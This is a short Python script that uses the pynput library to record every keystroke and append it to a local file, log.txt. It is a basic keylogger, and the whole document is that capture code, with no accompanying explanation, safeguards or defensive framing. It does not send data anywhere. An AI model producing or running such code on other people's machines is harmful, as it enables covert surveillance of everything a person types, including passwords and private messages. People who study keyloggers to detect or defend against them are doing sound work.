from pynput import keyboard
def on_press(key):
    try:
        character = {key.char}
        with open('log.txt', 'a') as file:
            file.write(str({key.char}))
    except AttributeError:
        with open('log.txt', 'a') as file:
            file.write(str({key}))

with keyboard.Listener(
    on_press=on_press) as listener:
    listener.join()
